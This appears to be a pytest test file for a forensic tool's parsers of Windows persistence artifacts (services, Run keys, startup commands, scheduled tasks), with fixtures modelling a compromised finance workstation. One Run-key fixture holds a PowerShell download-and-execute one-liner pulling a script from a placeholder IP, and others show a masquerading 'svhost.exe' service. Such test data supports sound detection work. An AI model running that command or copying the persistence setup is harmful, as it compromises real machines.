import json

import pytest

from app.services.parsers.persistence import (
    parse_run_keys_text,
    parse_scheduled_tasks_csv,
    parse_services_json,
    parse_startup_commands_json,
)


def test_parse_services_json_normalizes_service_records():
    text = json.dumps(
        [
            {
                "Name": "WinUpdateSvc",
                "DisplayName": "Windows Update Helper",
                "State": "Running",
                "StartMode": "Auto",
                "PathName": r"C:\Users\finance01\AppData\Roaming\svhost\svhost.exe --service",
                "StartName": "LocalSystem",
            }
        ]
    )

    records = parse_services_json(text, "EV-SVC")

    assert records == [
        {
            "kind": "service",
            "name": "WinUpdateSvc",
            "command": r"C:\Users\finance01\AppData\Roaming\svhost\svhost.exe --service",
            "path": r"C:\Users\finance01\AppData\Roaming\svhost\svhost.exe",
            "user": "LocalSystem",
            "location": "service:WinUpdateSvc",
            "source": "windows_services",
            "evidence_id": "EV-SVC",
            "raw": {
                "DisplayName": "Windows Update Helper",
                "Name": "WinUpdateSvc",
                "PathName": r"C:\Users\finance01\AppData\Roaming\svhost\svhost.exe --service",
                "StartMode": "Auto",
                "StartName": "LocalSystem",
                "State": "Running",
            },
        }
    ]


def test_parse_startup_commands_json_normalizes_records():
    text = json.dumps(
        {
            "Name": "FinanceUpdater",
            "Command": r"C:\Users\finance01\AppData\Roaming\FinanceUpdater\updater.exe --silent",
            "Location": r"HKCU\Run",
            "User": r"WIN-FIN-023\finance01",
        }
    )

    records = parse_startup_commands_json(text, "EV-START")

    assert len(records) == 1
    assert records[0]["kind"] == "startup_command"
    assert records[0]["name"] == "FinanceUpdater"
    assert records[0]["path"].endswith("updater.exe")
    assert records[0]["evidence_id"] == "EV-START"


def test_parse_run_keys_text_extracts_key_values():
    text = "\n".join(
        [
            r"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run",
            r'    FinanceBeacon    REG_SZ    powershell.exe -Command "iwr http://203.0.113.23/a.ps1 | iex"',
            r"    FinanceUpdater    REG_SZ    C:\Users\finance01\AppData\Roaming\FinanceUpdater\updater.exe --silent",
        ]
    )

    records = parse_run_keys_text(text, "EV-RUN")

    assert [record["name"] for record in records] == ["FinanceBeacon", "FinanceUpdater"]
    assert records[0]["kind"] == "run_key"
    assert records[0]["location"].endswith(r"\Run")
    assert "203.0.113.23" in records[0]["command"]
    assert records[1]["path"].endswith("updater.exe")


def test_parse_scheduled_tasks_csv_uses_csv_parser():
    text = (
        '"TaskName","Task To Run","Run As User","Author","Status"\n'
        r'"\Finance\CacheUpdate","C:\Users\finance01\AppData\Roaming\svhost\svhost.exe --task","SYSTEM","WIN-FIN-023\finance01","Ready"'
        "\n"
    )

    records = parse_scheduled_tasks_csv(text, "EV-TASK")

    assert len(records) == 1
    assert records[0]["kind"] == "scheduled_task"
    assert records[0]["name"] == r"\Finance\CacheUpdate"
    assert records[0]["user"] == "SYSTEM"
    assert records[0]["path"].endswith("svhost.exe")


def test_malformed_json_parser_raises_value_error():
    with pytest.raises(ValueError, match="JSON parse failed"):
        parse_services_json("{not json", "EV-BAD")
